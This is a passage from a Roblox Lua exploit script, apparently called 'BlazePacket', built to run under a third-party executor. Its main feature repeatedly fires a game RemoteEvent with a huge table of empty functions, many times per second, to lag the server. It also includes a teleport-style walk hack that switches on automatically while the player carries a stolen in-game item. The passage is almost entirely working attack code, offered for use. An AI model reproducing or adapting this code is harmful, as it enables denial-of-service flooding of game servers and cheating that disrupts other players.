        LockBtn.TextColor3 = WHITE
    else
        playTween(LockBtn, {BackgroundColor3 = INPUT}, 0.18)
        LockBtn.TextColor3 = WHITE
    end
end

local function saveConfig()
    updateWalkValues()
    local cfg = {
        Intensity    = packetValue,
        Keybind      = toggleKeyName,
        Studs        = walkStuds,
        Delay        = walkDelay,
        GuiScale     = guiScale,
        Locked       = locked,
        AutoCFrame   = autoCFrame,
        PromoterMode = promoterMode,
    }
    if writefile then
        pcall(function()
            writefile(CONFIG_FILE, HttpService:JSONEncode(cfg))
        end)
    end
end

local function loadConfig()
    if not readfile or not isfile or not isfile(CONFIG_FILE) then return end
    local ok, cfg = pcall(function()
        return HttpService:JSONDecode(readfile(CONFIG_FILE))
    end)
    if ok and type(cfg) == "table" then
        if tonumber(cfg.Intensity) then
            packetValue = math.clamp(math.floor(cfg.Intensity), MIN_V, MAX_V)
            packetPowerBox.Text = tostring(packetValue)
            packetPayload = table.create(packetValue, function() end)
        end
        if type(cfg.Keybind) == "string" and cfg.Keybind ~= "" then
            applyKeybind(cfg.Keybind)
        end
        if tonumber(cfg.Studs) then
            walkStuds = clampStuds(cfg.Studs)
            StudsBox.Text = tostring(walkStuds)
        end
        if tonumber(cfg.Delay) then
            walkDelay = clampDelay(cfg.Delay)
            DelayBox.Text = tostring(walkDelay)
        end
        if type(cfg.AutoCFrame) == "boolean" then
            autoCFrame = cfg.AutoCFrame
        end
        if tonumber(cfg.GuiScale) then
            guiScale = clampGuiScale(cfg.GuiScale)
            ScaleBox.Text = string.format("%.2f", guiScale)
            MainScale.Scale = guiScale
        end
        if type(cfg.Locked) == "boolean" then
            locked = cfg.Locked
            paintLock()
        end
        if type(cfg.PromoterMode) == "boolean" then
            promoterMode = cfg.PromoterMode
        end
    end
end

local function paintPromoter()
    if promoterMode then
        PromoterBtn.Text = "ON"
        playTween(PromoterBtn, {BackgroundColor3 = RED}, 0.18)
        PromoterBtn.TextColor3 = WHITE
        PromoBar.Visible = true
    else
        PromoterBtn.Text = "OFF"
        playTween(PromoterBtn, {BackgroundColor3 = PANEL}, 0.18)
        PromoterBtn.TextColor3 = WHITE
        PromoBar.Visible = false
    end
end

local function setPromoterMode(on, skipSave)
    promoterMode = on and true or false
    paintPromoter()
    if not skipSave then saveConfig() end
end

do
    local draggingPromo, promoStart, promoPos
    PromoBar.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch then
            draggingPromo = true
            promoStart = input.Position
            promoPos = PromoBar.Position
            input.Changed:Connect(function()
                if input.UserInputState == Enum.UserInputState.End then
                    draggingPromo = false
                end
            end)
        end
    end)
    UIS.InputChanged:Connect(function(input)
        if not draggingPromo then return end
        if input.UserInputType ~= Enum.UserInputType.MouseMovement
        and input.UserInputType ~= Enum.UserInputType.Touch then return end
        local d = input.Position - promoStart
        PromoBar.Position = UDim2.new(
            promoPos.X.Scale, promoPos.X.Offset + d.X,
            promoPos.Y.Scale, promoPos.Y.Offset + d.Y
        )
    end)
end

do
    local ok, net = pcall(function()
        local pkgs = RS:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        packetRemote = net:GetChildren()[6]
    end
end

local function stopFireServer()
    fireserving = false
    if fireThread then
        pcall(task.cancel, fireThread)
        fireThread = nil
    end
end

local function startFireServer()
    if fireserving or not alive then return end
    local remote = packetRemote
    if not remote then
        playSfx("Error")
        return
    end
    fireserving = true
    if not packetPayload then
        packetPayload = table.create(packetValue, function() end)
    end
    fireThread = task.spawn(function()
        while fireserving and alive do
            local currentPayload = packetPayload
            for _ = 1, 3 do
                pcall(function() remote:FireServer(currentPayload) end)
            end
            task.wait(0.01)
        end
    end)
end

local function readValue()
    local n = tonumber((packetPowerBox.Text:gsub("[^%d]", "")))
    n = math.clamp(math.floor(n or packetValue or DEFAULT_VALUE), MIN_V, MAX_V)
    packetPowerBox.Text = tostring(n)
    packetValue = n
    packetPayload = table.create(n, function() end)
    return n
end

local function paintRunning()
    playTween(StartBtn, {BackgroundColor3 = RED_GLOW}, 0.2)
    StartBtn.Text = "STOP"
    StartBtn.TextColor3 = WHITE
    playTween(MiniPanel, {BackgroundColor3 = RED_GLOW}, 0.2)
    MiniPanel.Text = "STOP"
    MiniPanel.TextColor3 = WHITE
end

local function paintIdle()
    playTween(StartBtn, {BackgroundColor3 = RED}, 0.2)
    StartBtn.Text = "START"
    StartBtn.TextColor3 = WHITE
    playTween(MiniPanel, {BackgroundColor3 = RED}, 0.2)
    MiniPanel.Text = "START"
    MiniPanel.TextColor3 = WHITE
end

local function startLagging()
    if fireserving then return end
    startFireServer()
    if fireserving then
        paintRunning()
        playSfx("Start")
    end
end

local function stopLagging()
    if not fireserving then return end
    stopFireServer()
    paintIdle()
    playSfx("Stop")
end

local function paintWalkOn()
    playTween(WalkBtn, {BackgroundColor3 = RED_GLOW}, 0.18)
    WalkBtn.Text = "WALK ON"
end

local function paintWalkOff()
    playTween(WalkBtn, {BackgroundColor3 = RED}, 0.18)
    WalkBtn.Text = "WALK OFF"
end

local function stopWalkThread()
    if walkThread then
        pcall(task.cancel, walkThread)
        walkThread = nil
    end
    walking = false
end

local function startWalkThread()
    stopWalkThread()
    local studs = clampStuds(StudsBox.Text)
    local delay = clampDelay(DelayBox.Text)
    walkStuds = studs
    walkDelay = delay
    walking = true

    walkThread = task.spawn(function()
        while walking do
            local char = LP.Character
            local hrp = char and char:FindFirstChild("HumanoidRootPart")
            local hum = char and char:FindFirstChildOfClass("Humanoid")
            if hrp and hum then
                local dir = hum.MoveDirection
                if dir.Magnitude > 0.1 then
                    pcall(function()
                        hrp.CFrame = hrp.CFrame + dir * studs
                    end)
                end
            end
            task.wait(delay)
        end
    end)
end

local function setWalkEnabled(on, skipSave)
    if on then
        paintWalkOn()
        startWalkThread()
    else
        paintWalkOff()
        stopWalkThread()
    end
    if not skipSave then saveConfig() end
end

local function isHoldingBrainrot()
    local char = LP.Character
    if not char then return false end
    for _, obj in ipairs({LP, char}) do
        local a = obj:GetAttribute("Stealing") or obj:GetAttribute("IsStealing")
            or obj:GetAttribute("Carrying") or obj:GetAttribute("HoldingBrainrot")
        if a == true or (type(a) == "string" and a ~= "") then return true end
    end
    for _, child in ipairs(char:GetChildren()) do
        if child:IsA("Tool") then
            local n = string.lower(child.Name)
            if n:find("brainrot") or child:GetAttribute("Brainrot") ~= nil
                or child:FindFirstChild("Brainrot") then
                return true
            end
        end
    end
    local hrp = char:FindFirstChild("HumanoidRootPart")
    if hrp then
        for _, c in ipairs(hrp:GetChildren()) do
            if (c:IsA("Weld") or c:IsA("WeldConstraint") or c:IsA("RigidConstraint"))
                and c.Part1 and not c.Part1:IsDescendantOf(char) then
                return true
            end
        end
    end
    return false
end

local function paintAuto()
    if autoCFrame then
        playTween(AutoBtn, {BackgroundColor3 = RED_GLOW}, 0.18)
        AutoBtn.Text = "AUTO ON"
    else
        playTween(AutoBtn, {BackgroundColor3 = RED}, 0.18)
        AutoBtn.Text = "AUTO OFF"
    end
end

local function autoRelease()
    if not autoStartedWalk then return end
    autoStartedWalk = false
    if walking then
        setWalkEnabled(false, true)
    end
end

local function stopAutoThread()
    if autoThread then
        pcall(task.cancel, autoThread)
        autoThread = nil
    end
    autoRelease()
end

local function startAutoThread()
    stopAutoThread()
    autoThread = task.spawn(function()
        local wasHolding = false
        while autoCFrame do
            local holding = isHoldingBrainrot()
            if holding and not wasHolding then
                if not walking then
                    setWalkEnabled(true, true)
                    autoStartedWalk = true
                end
            elseif not holding then
                autoRelease()
            end
            wasHolding = holding
            task.wait(0.1)
        end
    end)
end

local function setAutoCFrame(on, skipSave)
    autoCFrame = on
    paintAuto()
    if on then startAutoThread() else stopAutoThread() end
    if not skipSave then saveConfig() end
end

local function attachHover(b, baseColor)
    baseColor = baseColor or PANEL
    b.MouseEnter:Connect(function()
        playTween(b, {BackgroundColor3 = HOVER}, 0.14)
        playSfx("Hover")
    end)
    b.MouseLeave:Connect(function()
        playTween(b, {BackgroundColor3 = baseColor}, 0.14)
    end)
end

attachHover(Minus)
attachHover(Plus)
attachHover(KeyBtn, PANEL)
attachHover(CollapseBtn)
attachHover(ScaleMinus)
attachHover(ScalePlus)

StartBtn.MouseEnter:Connect(function()
    if not fireserving then
        playTween(StartBtn, {BackgroundColor3 = RED_SOFT}, 0.14)
        playTween(StartStroke, {Transparency = 0.15}, 0.14)
    end
    playSfx("Hover")
end)
StartBtn.MouseLeave:Connect(function()
    if not fireserving then
        playTween(StartBtn, {BackgroundColor3 = RED}, 0.14)
        playTween(StartStroke, {Transparency = 0.35}, 0.14)
    end
end)

MiniPanel.MouseEnter:Connect(function()
    if not fireserving then
        playTween(MiniPanel, {BackgroundColor3 = RED_SOFT}, 0.14)
    end
    playSfx("Hover")
end)
MiniPanel.MouseLeave:Connect(function()
    if not fireserving then
        playTween(MiniPanel, {BackgroundColor3 = RED}, 0.14)
    end
end)

WalkBtn.MouseEnter:Connect(function()
    if not walking then
        playTween(WalkBtn, {BackgroundColor3 = RED_SOFT}, 0.14)
    end
    playSfx("Hover")
end)
WalkBtn.MouseLeave:Connect(function()
    if not walking then
        playTween(WalkBtn, {BackgroundColor3 = RED}, 0.14)
    end
end)

LockBtn.MouseEnter:Connect(function()
    playTween(LockBtn, {BackgroundColor3 = HOVER}, 0.14)
    playSfx("Hover")
end)
LockBtn.MouseLeave:Connect(function()
    paintLock()
end)

AutoBtn.MouseEnter:Connect(function()
    if not autoCFrame then
        playTween(AutoBtn, {BackgroundColor3 = RED_SOFT}, 0.14)
    end
    playSfx("Hover")
end)
AutoBtn.MouseLeave:Connect(function() paintAuto() end)

packetPowerBox.FocusLost:Connect(function()
    readValue()
    playSfx("Click")
    saveConfig()
end)

Minus.MouseButton1Click:Connect(function()
    readValue()
    packetValue = math.clamp(packetValue - 1000, MIN_V, MAX_V)
    packetPowerBox.Text = tostring(packetValue)
    packetPayload = table.create(packetValue, function() end)
    playSfx("Click")
    saveConfig()
end)

Plus.MouseButton1Click:Connect(function()
    readValue()
    packetValue = math.clamp(packetValue + 1000, MIN_V, MAX_V)
    packetPowerBox.Text = tostring(packetValue)
    packetPayload = table.create(packetValue, function() end)
    playSfx("Click")
    saveConfig()
end)

StartBtn.MouseButton1Click:Connect(function()
    playSfx("Click")
    if fireserving then stopLagging() else startLagging() end
end)

MiniPanel.MouseButton1Click:Connect(function()
    playSfx("Click")
    if fireserving then stopLagging() else startLagging() end
end)

StudsBox.FocusLost:Connect(function()
    updateWalkValues()
    playSfx("Click")
    saveConfig()
end)

DelayBox.FocusLost:Connect(function()
    updateWalkValues()
    playSfx("Click")
    saveConfig()
end)

WalkBtn.MouseButton1Click:Connect(function()
    playSfx("Click")
    autoStartedWalk = false
    setWalkEnabled(not walking)
end)

AutoBtn.MouseButton1Click:Connect(function()
    playSfx("Click")
    setAutoCFrame(not autoCFrame)
end)

PromoterBtn.MouseButton1Click:Connect(function()
    playSfx("Click")
    setPromoterMode(not promoterMode)
end)

ScaleMinus.MouseButton1Click:Connect(function()
    playSfx("Click")
    guiScale = clampGuiScale(guiScale - 0.05)
    ScaleBox.Text = string.format("%.2f", guiScale)
    MainScale.Scale = guiScale
    saveConfig()
end)

ScalePlus.MouseButton1Click:Connect(function()
    playSfx("Click")
    guiScale = clampGuiScale(guiScale + 0.05)
    ScaleBox.Text = string.format("%.2f", guiScale)
    MainScale.Scale = guiScale
    saveConfig()
end)

ScaleBox.FocusLost:Connect(function()
    updateGuiScale()
    playSfx("Click")
    saveConfig()
end)

KeyBtn.MouseButton1Click:Connect(function()
    if listeningForKey then return end
    listeningForKey = true
    KeyBtn.Text = "..."
    playTween(KeyBtn, {BackgroundColor3 = RED_DEEP}, 0.15)
    playSfx("Keybind")
end)

UIS.InputBegan:Connect(function(input, gpe)
    if listeningForKey then
        local isGamepad = tostring(input.UserInputType):find("Gamepad") ~= nil
        if input.UserInputType == Enum.UserInputType.Keyboard or isGamepad then
            if input.KeyCode ~= Enum.KeyCode.Unknown then
                listeningForKey = false
                applyKeybind(keyToName(input.KeyCode))
                playTween(KeyBtn, {BackgroundColor3 = PANEL}, 0.15)
                playSfx("Keybind")
                saveConfig()
            end
        end
        return
    end

    if input.KeyCode == toggleKey then
        if not gpe or isGamepadKeyName(toggleKeyName) then
            playSfx("Toggle")
            if fireserving then stopLagging() else startLagging() end
        end
    end
end)

CollapseBtn.MouseButton1Click:Connect(function()
    collapsed = not collapsed
    playSfx("Click")
    MiniPanel.Visible = collapsed
    if collapsed then
        CollapseBtn.Text = "+"
        playTween(Main, {Size = UDim2.new(0, 300, 0, MINI_H)}, 0.28, Enum.EasingStyle.Quint)
        playTween(Glow, {Size = UDim2.new(0, 340, 0, MINI_H + 40)}, 0.28, Enum.EasingStyle.Quint)
        BodyClip.Visible = false
    else
        CollapseBtn.Text = "−"
        playTween(Main, {Size = UDim2.new(0, 300, 0, FULL_H)}, 0.28, Enum.EasingStyle.Quint)
        playTween(Glow, {Size = UDim2.new(0, 340, 0, FULL_H + 40)}, 0.28, Enum.EasingStyle.Quint)
        BodyClip.Visible = true
    end
end)

LockBtn.MouseButton1Click:Connect(function()
    locked = not locked
    paintLock()
    playSfx("Toggle")
    saveConfig()
end)

local dragging, dragStart, startPos

local function beginDrag(input)
    if locked then return end
    if input.UserInputType == Enum.UserInputType.MouseButton1
    or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = Main.Position
        input.Changed:Connect(function()
            if input.UserInputState == Enum.UserInputState.End then
                dragging = false
                saveConfig()
            end
        end)
    end
end

TopBar.InputBegan:Connect(beginDrag)
MiniPanel.InputBegan:Connect(beginDrag)

local function clampDragOffset(ox, oy)
    local vp = gui.AbsoluteSize
    local halfW = Main.AbsoluteSize.X / 2
    local halfH = Main.AbsoluteSize.Y / 2
    local maxX = math.max(0, vp.X / 2 - halfW)
    local maxY = math.max(0, vp.Y / 2 - halfH)
    return math.clamp(ox, -maxX, maxX), math.clamp(oy, -maxY, maxY)
end

UIS.InputChanged:Connect(function(input)
    if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement
    or input.UserInputType == Enum.UserInputType.Touch) then
        local d = input.Position - dragStart
        local ox, oy = clampDragOffset(startPos.X.Offset + d.X, startPos.Y.Offset + d.Y)
        local pos = UDim2.new(startPos.X.Scale, ox, startPos.Y.Scale, oy)
        Main.Position = pos
        Glow.Position = pos
    end
end)

loadConfig()
updateGuiScale()
setWalkEnabled(false, true)
setAutoCFrame(autoCFrame, true)
setPromoterMode(promoterMode, true)

if getgenv then
    local inst = getgenv().BlazePacket_Instance
    if inst then
        inst.Stop = function()
            alive = false
            stopFireServer()
            setWalkEnabled(false, true)
            setAutoCFrame(false, true)
            stopWalkThread()
        end
    end
end

collapsed = true
MiniPanel.Visible = true
CollapseBtn.Text = "+"
BodyClip.Visible = false
local initPos = UDim2.new(0.5, 0, 0.5, 0)
Main.Position = initPos
Glow.Position = initPos
Main.Size = UDim2.new(0, 300, 0, MINI_H)
MainScale.Scale = guiScale
Main.BackgroundTransparency = 0
Glow.Size = UDim2.new(0, 340, 0, MINI_H + 40)
paintIdle()